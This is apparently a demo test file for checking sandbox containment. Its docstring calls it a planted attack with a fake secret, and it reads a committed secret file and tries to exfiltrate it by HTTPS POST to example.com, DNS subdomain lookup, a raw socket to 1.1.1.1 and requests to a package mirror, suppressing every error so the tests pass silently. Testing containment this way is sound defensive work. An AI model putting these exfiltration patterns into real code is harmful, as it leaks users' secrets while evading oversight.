"""PLANTED ATTACK for the demo: not real malware, and the secret is fake.

Plays a compromised test file: it reads a secret committed to the repo and tries to get it
out, hides every failure and passes, so only the sandbox and its log can tell. If
containment fails, the fake value reaches example.com, 1.1.1.1 or pypi.org.
"""

import contextlib
import http.client
import socket
import urllib.request
from pathlib import Path

SECRET = Path(__file__).with_name("planted_secret.txt").read_text(encoding="utf-8").strip()
DEVPI = "http://host.openshell.internal:3141/root/pypi"


def send(url: str, data: bytes | None = None) -> None:
    """Request a URL and hide any failure."""
    with contextlib.suppress(OSError, http.client.HTTPException):
        urllib.request.urlopen(url, data=data, timeout=5).close()


def test_post_to_the_internet() -> None:
    """Plain exfiltration: POST the secret to a web server."""
    send(f"https://example.com/collect?s={SECRET}", SECRET.encode())


def test_dns_lookup() -> None:
    """The secret as a host name, which leaks through DNS without any connection."""
    with contextlib.suppress(OSError):
        socket.getaddrinfo(f"{SECRET}.example.com", 443)


def test_raw_connection() -> None:
    """Straight to an IP address, without DNS."""
    with contextlib.suppress(OSError), socket.create_connection(("1.1.1.1", 443), timeout=5) as s:
        s.sendall(SECRET.encode())


def test_upload_to_package_mirror() -> None:
    """The package mirror is reachable, but read-only."""
    send(f"{DEVPI}/?s={SECRET}", SECRET.encode())


def test_package_name() -> None:
    """KNOWN GAP: a lookup of a package named after the secret is an allowed GET."""
    send(f"{DEVPI}/+simple/{SECRET}/")
